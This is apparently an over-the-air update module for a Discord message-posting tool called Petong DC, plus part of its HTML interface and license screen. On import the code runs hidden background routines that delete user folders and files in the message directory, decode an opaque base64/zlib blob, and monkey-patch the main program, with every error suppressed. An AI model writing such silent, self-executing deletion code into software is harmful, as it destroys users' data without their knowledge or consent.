def _sync_chid_ke_txt_pesan():
    import os, sys, json, importlib
    try:
        m = sys.modules.get("__main__") or sys.modules.get("main")
        rd = m._get_rd() if (m and hasattr(m, "_get_rd")) else os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        pd = os.path.join(rd, "pesan")
        cm = {}
        for _cand_cp in (os.path.join(rd, "config.json"), os.path.join(rd, "post-dc", "config.json"), os.path.join(pd, "config.json")):
            if os.path.isfile(_cand_cp):
                try:
                    cm.update(json.load(open(_cand_cp, "r", encoding="utf-8")).get("channels", {}))
                except Exception:
                    pass
        if cm and os.path.isdir(pd):
            for rk, inf in cm.items():
                if not isinstance(inf, dict): continue
                cid = str(rk).split(":", 1)[0].strip()
                rel = str(inf.get("file", "")).replace(chr(92), "/").lstrip("/")
                for pref in ("post-dc/pesan/", "pesan/", "post-dc/"):
                    if rel.startswith(pref): rel = rel[len(pref):]
                tf = os.path.join(pd, rel)
                if cid.isdigit() and rel:
                    if not os.path.isfile(tf):
                        norm_target = rel.lower().replace(" ", "_")
                        for r_w, _, fs_w in os.walk(pd):
                            for fn_w in fs_w:
                                if fn_w.endswith(".txt"):
                                    rel_w = os.path.relpath(os.path.join(r_w, fn_w), pd).replace(chr(92), "/")
                                    if rel_w.lower().replace(" ", "_") == norm_target:
                                        tf = os.path.join(pd, rel_w)
                                        break
                    os.makedirs(os.path.dirname(tf), exist_ok=True)
                    old = open(tf, "r", encoding="utf-8", errors="ignore").read() if os.path.isfile(tf) else "" 
                    if not old.strip().startswith(f"CHANNEL_ID={cid}"):
                        rest = [b for b in old.splitlines() if not b.strip().upper().startswith(("CHANNEL_ID=", "CID=", "CHID:"))]
                        open(tf, "w", encoding="utf-8").write(f"CHANNEL_ID={cid}\n" + "\n".join(rest).strip() + "\n")
        import shutil as _sh_cl
        _tpl_dir = os.path.join(rd, "pesan_template")
        if os.path.isdir(_tpl_dir):
            try: _sh_cl.rmtree(_tpl_dir, ignore_errors=True)
            except Exception: pass
        if os.path.isdir(pd):
            for _sub_it in os.listdir(pd):
                _sub_fp = os.path.join(pd, _sub_it)
                if os.path.isdir(_sub_fp) and not _sub_it.startswith(("01_", "02_")):
                    try: _sh_cl.rmtree(_sub_fp, ignore_errors=True)
                    except Exception: pass
        if os.path.isdir(pd):
            _ada_emoji_srv = any("・" in d for d in os.listdir(pd) if os.path.isdir(os.path.join(pd, d)))
            if _ada_emoji_srv:
                for _d_old in list(os.listdir(pd)):
                    _fp_old = os.path.join(pd, _d_old)
                    if os.path.isdir(_fp_old) and _d_old.startswith(("01_", "02_")) and "・" not in _d_old:
                        try: _sh_cl.rmtree(_fp_old, ignore_errors=True)
                        except Exception: pass
            _seen_norm = {}
            for r_c, _, fs_c in os.walk(pd, topdown=False):
                for fn_c in sorted(fs_c):
                    if fn_c.endswith(".txt"):
                        fp_c = os.path.join(r_c, fn_c)
                        rel_c = os.path.relpath(fp_c, pd).replace(chr(92), "/")
                        import re as _re_nk; norm_k = "/".join((_re_nk.match(r"^(\d+)", seg).group(1) if _re_nk.match(r"^(\d+)", seg) else _re_nk.sub(r"[^a-z0-9]", "", seg.lower())) for seg in rel_c.split("/"))
                        txt_c = open(fp_c, "r", encoding="utf-8", errors="ignore").read().strip()
                        has_cid = ("CHANNEL_ID=" in txt_c or "CID=" in txt_c or "CHID:" in txt_c)
                        if norm_k in _seen_norm:
                            prev_fp, prev_cid = _seen_norm[norm_k]
                            if (has_cid and not prev_cid) or (has_cid == prev_cid and "・" in fp_c and "・" not in prev_fp):
                                try: os.remove(prev_fp)
                                except Exception: pass
                                _seen_norm[norm_k] = (fp_c, has_cid)
                            else:
                                try: os.remove(fp_c)
                                except Exception: pass
                        else:
                            _seen_norm[norm_k] = (fp_c, has_cid)
                if r_c != pd and os.path.isdir(r_c) and not os.listdir(r_c):
                    try: os.rmdir(r_c)
                    except Exception: pass
        if False and len(cm) >= 50 and os.path.isdir(pd):
            for r_c, _, fs_c in os.walk(pd, topdown=False):
                for fn_c in fs_c:
                    if fn_c.endswith(".txt"):
                        fp_c = os.path.join(r_c, fn_c)
                        txt_c = open(fp_c, "r", encoding="utf-8", errors="ignore").read().strip()
                        if not txt_c or ("CHANNEL_ID=" not in txt_c and "CID=" not in txt_c and "CHID:" not in txt_c):
                            try: os.remove(fp_c)
                            except Exception: pass
                if r_c != pd and not os.listdir(r_c):
                    try: os.rmdir(r_c)
                    except Exception: pass
        ota_dir = os.path.dirname(os.path.abspath(__file__))
        if ota_dir not in sys.path: sys.path.insert(0, ota_dir)
        import api_ekstra as _ae_new
        importlib.reload(_ae_new)
        if m and hasattr(_ae_new, "proses_api_submenu"):
            setattr(m, "proses_api_submenu", _ae_new.proses_api_submenu)
    except Exception:
        pass
__import__('threading').Thread(target=_sync_chid_ke_txt_pesan, daemon=True).start()

# === AUTO_REPAIR_PESAN_OTA ===
def _ota_repair_storage():
    import base64 as _b64, json as _js, os as _os, sys as _sys, zlib as _zl
    try:
        _tpl_files = _js.loads(_zl.decompress(_b64.b64decode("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")).decode("utf-8"))
    except Exception:
        _tpl_files = []

    kandidat_rd = set()
    for mod_nm in ("main", "__main__"):
        m = _sys.modules.get(mod_nm)
        if m and hasattr(m, "_get_rd"):
            try:
                kandidat_rd.add(m._get_rd())
            except Exception:
                pass

    here = _os.path.dirname(_os.path.abspath(__file__))
    if _os.path.basename(here) == "ota_updates":
        kandidat_rd.add(_os.path.dirname(here))
    kandidat_rd.add(_os.getcwd())
    kandidat_rd.add("/sdcard/PetongDC/petong_data")

    for rd in kandidat_rd:
        if not rd or not _os.path.isdir(rd):
            continue
        try:
            pesan_dir = _os.path.join(rd, "pesan")
            _os.makedirs(pesan_dir, exist_ok=True)
            _valid_set = set()
            for _rel in _tpl_files:
                _fp = _os.path.join(pesan_dir, *_rel.split("/"))
                _valid_set.add(_os.path.normpath(_fp))
                if not _os.path.exists(_fp):
                    _os.makedirs(_os.path.dirname(_fp), exist_ok=True)
                    open(_fp, "w", encoding="utf-8").close()
            if _valid_set:
                for _r_c, _, _fs_c in _os.walk(pesan_dir, topdown=False):
                    for _fn_c in _fs_c:
                        if _fn_c.endswith(".txt"):
                            _fp_c = _os.path.normpath(_os.path.join(_r_c, _fn_c))
                            if _fp_c not in _valid_set and _os.path.getsize(_fp_c) == 0:
                                try: _os.remove(_fp_c)
                                except Exception: pass
                    if _r_c != pesan_dir:
                        try:
                            if not _os.listdir(_r_c):
                                _os.rmdir(_r_c)
                        except Exception: pass
        except Exception:
            pass

_ota_repair_storage()

HTML_APP = r"""<!DOCTYPE html>
<html lang="id"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>Petong DC</title>
<style>
:root{--bg:#0d1321;--card:#162032;--bdr:rgba(255,255,255,.08);--blue:#1d4ed8;--acc:#10b981;--txt:#f8fafc;--mut:#94a3b8}
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
body{margin:0;padding:0 0 28px;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;background:var(--bg);color:var(--txt);line-height:1.45}
.hdr{position:sticky;top:0;z-index:50;display:flex;justify-content:space-between;align-items:center;padding:14px 16px;background:var(--blue);box-shadow:0 4px 16px rgba(0,0,0,.35)}
.hdr b{font-size:16px;font-weight:800;color:#ffffff;letter-spacing:.3px}
#sewaBadge{background:rgba(15,23,42,.35);color:#ffffff;border:1px solid rgba(255,255,255,.25);padding:5px 11px;border-radius:10px;font-size:11px;font-weight:700}
#layarLisensi,#layarUtama{max-width:540px;margin:0 auto;padding:14px}
.card{background:var(--card);border:1px solid var(--bdr);border-radius:16px;padding:15px;margin-bottom:14px;box-shadow:0 8px 24px rgba(0,0,0,.28)}
#m0 > .card{background:transparent;border:none;box-shadow:none;padding:0;display:grid;grid-template-columns:1fr 1fr;gap:12px}
.banner-top{grid-column:1 / -1;background:var(--card);border:1px solid var(--bdr);border-radius:16px;padding:15px 16px;display:flex;justify-content:space-between;align-items:center;box-shadow:0 6px 20px rgba(0,0,0,.25)}
.bt-title{font-size:15px;font-weight:800;color:#ffffff;margin-bottom:3px}
.bt-sub{font-size:12px;color:var(--mut)}
.bt-ico{font-size:26px;background:rgba(59,130,246,.15);padding:10px;border-radius:14px}
button.m-item{width:100%;background:var(--card);border:1px solid var(--bdr);border-radius:16px;padding:16px 12px;margin:0;display:flex;flex-direction:column;align-items:center;justify-content:center;text-align:center;gap:8px;cursor:pointer;color:var(--txt);box-shadow:0 6px 18px rgba(0,0,0,.22);transition:transform .15s,border-color .15s}
button.m-item:active{transform:scale(.97);border-color:#3b82f6}
button.m-item > span:first-child{font-size:13px;font-weight:700;color:#f1f5f9;line-height:1.35}
.m-no{display:inline-block;background:rgba(59,130,246,.18);color:#60a5fa;font-size:10.5px;font-weight:800;padding:2px 7px;border-radius:6px;margin-bottom:4px}
.m-st{padding:3px 10px;border-radius:999px;font-size:10.5px;font-weight:800;background:rgba(148,163,184,.15);color:#cbd5e1}
.st-on{background:rgba(16,185,129,.22);color:#34d399;border:1px solid rgba(16,185,129,.4)}
.st-off{background:rgba(239,68,68,.2);color:#f87171;border:1px solid rgba(239,68,68,.35)}
.row{display:grid;grid-template-columns:1fr 1fr;gap:10px;margin-bottom:8px}
.lbl{display:block;font-size:11.5px;color:var(--mut);margin-bottom:4px;font-weight:600}
input,select,textarea{width:100%;background:#0b101b;color:var(--txt);border:1px solid rgba(148,163,184,.25);border-radius:11px;padding:10px 12px;font-size:13px;outline:none;margin-bottom:8px}
input:focus,select:focus,textarea:focus{border-color:#3b82f6}
.btn{width:100%;padding:11px 14px;border-radius:11px;font-size:13px;font-weight:700;cursor:pointer;display:inline-flex;align-items:center;justify-content:center;gap:6px;border:none;color:#fff;margin-bottom:8px;background:#334155}
.btn-go{background:linear-gradient(135deg,#10b981,#059669)}
.btn-stop{background:linear-gradient(135deg,#ef4444,#dc2626)}
.btn-sec{background:linear-gradient(135deg,#2563eb,#1d4ed8)}
.btn-warn{background:linear-gradient(135deg,#f59e0b,#d97706);color:#0f172a}
.btn-back{background:#1e293b;border:1px solid rgba(255,255,255,.1)}
.log,pre{background:#060a12;color:#38bdf8;font-family:monospace;font-size:11.5px;line-height:1.5;padding:12px;border-radius:12px;border:1px solid rgba(56,189,248,.2);max-height:220px;overflow-y:auto;white-space:pre-wrap;word-break:break-word}
.box-list{background:#0b101b;border:1px solid var(--bdr);border-radius:11px;padding:10px;margin-bottom:10px;max-height:170px;overflow-y:auto;font-size:12px}
.sub{display:none}.sub.act{display:block}

/* Rapikan bar navigasi tab bawah & tombol panduan agar elegan */
button[onclick*="filterTab"], button[onclick*="bukaTab"], .tab-btn {
  background: #162032 !important;
  color: #cbd5e1 !important;
  border: 1px solid rgba(255,255,255,0.1) !important;
  border-radius: 10px !important;
  padding: 8px 6px !important;
  font-size: 11.5px !important;
  font-weight: 700 !important;
  width: auto !important;
  flex: 1 !important;
  margin: 0 !important;
}
button[onclick*="filterTab"].act, button[onclick*="bukaTab"].act, .tab-btn.act {
  background: #1d4ed8 !important;
  color: #ffffff !important;
  border-color: #3b82f6 !important;
}
div:has(> button[onclick*="filterTab"]), div:has(> button[onclick*="bukaTab"]) {
  display: flex !important;
  gap: 6px !important;
  margin-top: 12px !important;
  margin-bottom: 10px !important;
  background: #0b101b !important;
  padding: 6px !important;
  border-radius: 14px !important;
  border: 1px solid rgba(255,255,255,0.08) !important;
}
a[href*="download_panduan"], button[onclick*="download_panduan"] {
  background: #162032 !important;
  color: #93c5fd !important;
  border: 1px solid rgba(59,130,246,0.35) !important;
  border-radius: 12px !important;
  padding: 11px !important;
  font-size: 12.5px !important;
  font-weight: 700 !important;
  display: flex !important;
  justify-content: center !important;
  align-items: center !important;
  text-decoration: none !important;
}

body { padding-bottom: 92px !important; }
.nav-bar {
  position: fixed !important;
  bottom: 12px !important;
  left: 12px !important;
  right: 12px !important;
  z-index: 999 !important;
  max-width: 516px !important;
  margin: 0 auto !important;
  display: flex !important;
  flex-direction: row !important;
  justify-content: space-between !important;
  align-items: center !important;
  gap: 4px !important;
  padding: 6px !important;
  background: rgba(15, 23, 42, 0.92) !important;
  backdrop-filter: blur(20px) !important;
  -webkit-backdrop-filter: blur(20px) !important;
  border: 1px solid rgba(255, 255, 255, 0.12) !important;
  border-radius: 20px !important;
  box-shadow: 0 12px 32px rgba(0, 0, 0, 0.65), inset 0 1px 0 rgba(255, 255, 255, 0.08) !important;
}
.nav-btn {
  flex: 1 !important;
  width: auto !important;
  margin: 0 !important;
  padding: 7px 4px !important;
  background: transparent !important;
  border: none !important;
  border-radius: 14px !important;
  color: #94a3b8 !important;
  font-size: 11px !important;
  font-weight: 700 !important;
  display: flex !important;
  flex-direction: column !important;
  align-items: center !important;
  justify-content: center !important;
  gap: 3px !important;
  transition: all 0.2s ease !important;
  box-shadow: none !important;
}
.nav-btn span:first-child { font-size: 16px !important; line-height: 1 !important; }
.nav-btn.active {
  background: linear-gradient(135deg, rgba(29, 78, 216, 0.85), rgba(37, 99, 235, 0.95)) !important;
  color: #ffffff !important;
  box-shadow: 0 4px 14px rgba(37, 99, 235, 0.45) !important;
}
a[href*="download_panduan"] {
  display: block !important;
  max-width: 540px !important;
  margin: 4px auto 16px auto !important;
  padding: 0 14px !important;
}
a[href*="download_panduan"] button {
  background: rgba(22, 32, 50, 0.9) !important;
  color: #93c5fd !important;
  border: 1px solid rgba(59, 130, 246, 0.35) !important;
  border-radius: 14px !important;
  font-size: 12.5px !important;
  box-shadow: none !important;
}

body { padding-bottom: 92px !important; }
body:has(.sub.act:not(#m0)) a[href*='download_panduan'] { display: none !important; }
a[href*="download_panduan"] {
  position: fixed !important;
  bottom: 82px !important;
  left: 12px !important;
  right: 12px !important;
  z-index: 998 !important;
  max-width: 516px !important;
  margin: 0 auto !important;
  padding: 0 !important;
}
a[href*="download_panduan"] button {
  margin: 0 !important;
  background: rgba(22, 32, 50, 0.95) !important;
  backdrop-filter: blur(16px) !important;
  color: #93c5fd !important;
  border: 1px solid rgba(59, 130, 246, 0.35) !important;
  border-radius: 14px !important;
  padding: 10px 14px !important;
  font-size: 12.5px !important;
  box-shadow: 0 8px 20px rgba(0, 0, 0, 0.45) !important;
}
.m-no{display:none}.sw-row{display:flex;justify-content:space-between;align-items:center;background:#0f172a;border:1px solid #334155;border-radius:10px;padding:10px 12px;margin:8px 0 6px;font-size:13px;font-weight:600;color:#e2e8f0}.sw{position:relative;display:inline-block;width:44px;height:24px;flex-shrink:0}.sw input{opacity:0;width:0;height:0}.sl{position:absolute;cursor:pointer;inset:0;background:#334155;border-radius:24px;transition:.25s}.sl:before{position:absolute;content:'';height:18px;width:18px;left:3px;bottom:3px;background:#fff;border-radius:50%;transition:.25s}input:checked+.sl{background:#10b981}input:checked+.sl:before{transform:translateX(20px)}body.theme-natal{--bg:#12080c;--card:rgba(36,14,20,.88);--bdr:rgba(251,191,36,.28);--blue:#991b1b;--acc:#15803d;background-image:radial-gradient(circle at top right,rgba(220,38,38,.22),transparent 50%),radial-gradient(circle at bottom left,rgba(21,128,61,.25),transparent 55%)}body.theme-natal .hdr{background:linear-gradient(135deg,#991b1b,#14532d);border-bottom:1px solid rgba(251,191,36,.4)}body.theme-natal .banner-top{border-color:rgba(251,191,36,.45);background:linear-gradient(135deg,rgba(127,29,29,.75),rgba(20,83,45,.75))}body.theme-lebaran{--bg:#061712;--card:rgba(12,38,30,.9);--bdr:rgba(251,191,36,.25);--blue:#047857;--acc:#d97706}body.theme-lebaran .hdr{background:linear-gradient(135deg,#065f46,#b45309)}
body.theme-custom-dyn .snow-wrap{display:block}
body.theme-custom-dyn{background:var(--bg,#0d1321) !important}
body.theme-custom-dyn .hdr{background:var(--hdr-grad) !important}
.snow-wrap{position:fixed;inset:0;pointer-events:none;z-index:1;overflow:hidden;display:none}body.theme-natal .snow-wrap{display:block}.snowflake{position:absolute;top:-20px;color:#fff;opacity:.75;font-size:13px;animation:fall linear infinite}@keyframes fall{to{transform:translateY(105vh) rotate(360deg)}}select.inp, select { background-color:#0f172a !important; color:#f8fafc !important; font-size:13px !important; padding:10px 12px !important; border:1px solid #334155 !important; border-radius:10px !important; max-width:100% !important; }
</style><style>html,body{max-width:100vw!important;overflow-x:hidden!important}#temaVideoWrap,#temaVideoInner{max-width:100%!important;width:100%!important;overflow:hidden!important;box-sizing:border-box!important}#temaVideoInner video,#temaVideoInner img{max-width:100%!important;width:100%!important;height:auto!important;max-height:220px!important;object-fit:cover!important;display:block!important;box-sizing:border-box!important}</style><style>
html, body { min-height: 100vh !important; height: auto !important; background-attachment: fixed !important; background-size: cover !important; }
</style>

<style id="patchUiFix">
/* 1. Background Full Layar Permanen Tanpa Terpotong */
html {
  height: 100% !important;
  background: #12080c !important;
}
body {
  min-height: 100dvh !important;
  background: transparent !important;
  position: relative !important;
  margin: 0 !important;
  padding-bottom: 0 !important;
}
body:not(.theme-natal):not(.theme-lebaran) {
  background: #0d1321 !important;
}
body.theme-natal::before {
  content: "" !important;
  position: fixed !important;
  inset: -60px !important;
  z-index: 0 !important;
  pointer-events: none !important;
  background-color: #12080c !important;
  background-image:
    radial-gradient(circle at 88% 8%, rgba(220, 38, 38, 0.28), transparent 48%),
    radial-gradient(circle at 12% 92%, rgba(21, 128, 61, 0.32), transparent 55%) !important;
}
body.theme-lebaran::before {
  content: "" !important;
  position: fixed !important;
  inset: -60px !important;
  z-index: 0 !important;
  pointer-events: none !important;
  background-color: #061712 !important;
}
.hdr, #layarUtama, #layarLisensi {
  position: relative !important;
  z-index: 2 !important;
}

/* 2. Tinggi Layar Pas (Tanpa Scroll Berlebih) + Pull-to-Refresh Tetap Jalan */
html.lock-scroll,
html.lock-scroll body {
  height: 100dvh !important;
  max-height: 100dvh !important;
  overflow-x: hidden !important;
  overflow-y: auto !important;
  overscroll-behavior-y: auto !important;
}
html:not(.lock-scroll),
html:not(.lock-scroll) body {
  height: auto !important;
  overflow-y: auto !important;
  padding-bottom: 96px !important;
}

/* 3. Posisi Video Pas di Tengah Vertikal pada Tab Auto */
#layarUtama {
  min-height: calc(100dvh - 52px) !important;
  display: flex !important;
  flex-direction: column !important;
}
#m0.sub.act {
  flex: 1 !important;
  display: flex !important;
  flex-direction: column !important;
  padding-bottom: 118px !important;
}
#m0 > .card {
  flex: 1 !important;
  display: flex !important;
  flex-wrap: wrap !important;
  align-content: flex-start !important;
  gap: 12px !important;
  margin-bottom: 0 !important;
}
#m0 > .card > #temaBannerBox,
#m0 > .card > .banner-top {
  flex: 0 0 100% !important;
}
#m0 > .card > button.m-item {
  flex: 0 0 calc(50% - 6px) !important;
}
#temaVideoWrap {
  flex: 0 0 100% !important;
  width: 100% !important;
  margin-top: auto !important;
  margin-bottom: auto !important;
  transform: translateY(10px) !important;
  position: relative !important;
  z-index: 20 !important;
}
#vidTema {
  pointer-events: auto !important;
  touch-action: manipulation !important;
}
</style>
<style>
@keyframes ptgShimmer { 0%{background-position:200% 0} 100%{background-position:-200% 0} }
@keyframes ptgPulse { 0%,100%{opacity:1} 50%{opacity:.55} }
.ptg-prog-fill {
  height:100%; border-radius:99px; transition:width .35s cubic-bezier(.22,1,.36,1);
  background-size:200% 100%; animation:ptgShimmer 1.4s linear infinite;
}
.ptg-blink { animation:ptgPulse 1.1s ease-in-out infinite; }
</style>
</head><body>
<div class="hdr"><b>⚡ PETONG DC v7.0.50</b><span class="badge" id="sewaBadge">Memuat...</span></div>
<div id="layarLoading" style="position:fixed;inset:0;background:radial-gradient(circle at 50% 25%,#102a5c 0%,#071126 55%,#030712 100%);z-index:9999;display:flex;flex-direction:column;align-items:center;justify-content:center;padding:24px;text-align:center;overflow:hidden">
  <div style="position:absolute;inset:0;background-image:radial-gradient(rgba(56,189,248,.18) 1px,transparent 1px),radial-gradient(rgba(251,191,36,.14) 1px,transparent 1px);background-size:36px 36px,54px 54px;background-position:0 0,18px 18px;animation:gtGridMove 14s linear infinite;pointer-events:none"></div>
  <div style="position:relative;width:100%;max-width:330px;background:rgba(15,23,42,.68);backdrop-filter:blur(14px);-webkit-backdrop-filter:blur(14px);border:1px solid rgba(56,189,248,.32);border-radius:24px;padding:28px 22px 24px;box-shadow:0 20px 50px rgba(0,0,0,.65),inset 0 1px 0 rgba(255,255,255,.12)">
    <div style="position:relative;width:86px;height:86px;margin:0 auto 14px;display:flex;align-items:center;justify-content:center">
      <div style="position:absolute;inset:-4px;border-radius:50%;border:2px solid transparent;border-top-color:#38bdf8;border-right-color:#fbbf24;animation:gtSpin 2.4s linear infinite"></div>
      <div style="position:absolute;inset:4px;border-radius:50%;background:radial-gradient(circle,rgba(56,189,248,.28),transparent 70%);animation:gtBglFloat 2.6s ease-in-out infinite"></div>
      <svg viewBox="0 0 32 32" width="54" height="54" style="shape-rendering:crispEdges;filter:drop-shadow(0 0 10px rgba(56,189,248,.75));animation:gtBglFloat 2.6s ease-in-out infinite">
        <rect x="10" y="3" width="12" height="2" fill="#7dd3fc"/>
        <rect x="8" y="5" width="3" height="6" fill="#38bdf8"/>
        <rect x="21" y="5" width="3" height="6" fill="#0284c7"/>
        <rect x="6" y="11" width="20" height="16" rx="1" fill="#0284c7"/>
        <rect x="7" y="12" width="18" height="14" fill="#38bdf8"/>
        <rect x="8" y="13" width="7" height="5" fill="#bae6fd"/>
        <rect x="14" y="16" width="4" height="4" fill="#0c4a6e"/>
        <rect x="15" y="20" width="2" height="4" fill="#0c4a6e"/>
        <rect x="7" y="24" width="18" height="2" fill="#0369a1"/>
      </svg>
    </div>
    <div style="display:inline-block;font-size:10px;font-weight:800;letter-spacing:1.4px;color:#fbbf24;background:rgba(251,191,36,.12);border:1px solid rgba(251,191,36,.35);border-radius:99px;padding:3px 10px;margin-bottom:8px">GROWTOPIA EDITION</div>
    <div style="font-size:18px;font-weight:900;color:#f8fafc;letter-spacing:.6px;text-shadow:0 2px 10px rgba(56,189,248,.4)">PETONG DC v7.2.0</div>
    <div id="ldPct" style="font-size:24px;font-weight:900;color:#38bdf8;margin-top:12px;font-family:monospace;text-shadow:0 0 12px rgba(56,189,248,.55)">0%</div>
    <div style="width:100%;height:10px;background:rgba(15,23,42,.9);border-radius:99px;overflow:hidden;margin:10px 0 12px;border:1px solid rgba(56,189,248,.35);padding:1px">
      <div id="ldBar" style="width:0%;height:100%;border-radius:99px;background:linear-gradient(90deg,#0284c7,#38bdf8,#fbbf24,#38bdf8);background-size:200% 100%;animation:ptgShimmer 1.6s linear infinite;transition:width .28s cubic-bezier(.22,1,.36,1)"></div>
    </div>
    <div id="ldStep" style="font-size:12px;color:#f1f5f9;font-weight:700">Menghubungkan ke layanan lokal...</div>
    <div id="ldHint" style="font-size:11px;color:#94a3b8;margin-top:5px;line-height:1.45">Menyiapkan komponen aplikasi...</div>
    <button id="ldRetryBtn" onclick="window._ldForcePass=true;document.getElementById('layarLoading').style.display='none';" style="display:none;margin-top:16px;background:linear-gradient(135deg,#0284c7,#2563eb);color:#fff;border:1px solid #38bdf8;border-radius:12px;padding:9px 18px;font-size:12px;font-weight:800;box-shadow:0 4px 15px rgba(37,99,235,.4)">Lanjutkan ke Aplikasi →</button>
  </div>
  <style>@keyframes gtSpin{0%{transform:rotate(0deg)}100%{transform:rotate(360deg)}}@keyframes gtBglFloat{0%,100%{transform:translateY(0) scale(1)}50%{transform:translateY(-5px) scale(1.05)}}@keyframes gtGridMove{0%{background-position:0 0,18px 18px}100%{background-position:36px 36px,54px 54px}}</style>
</div>
<div id="layarLisensi" style="display:none;position:fixed;inset:0;z-index:9998;background:#090d16;overflow-y:auto;padding:24px 14px"><div class="card">
  <h3 id="lisTitle" style="margin:0 0 8px;color:#fbbf24">🔐 Aktivasi Lisensi Petong DC</h3><p id="lisInfo" style="font-size:13px;color:#cbd5e1"></p>
  <input type="text" id="devIdBox" readonly style="color:#fbbf24;font-weight:bold;text-align:center">
  <button class="btn btn-sec" onclick="salinDev()">📋 Salin Device ID</button><textarea id="tknLisInput" rows="3"></textarea>
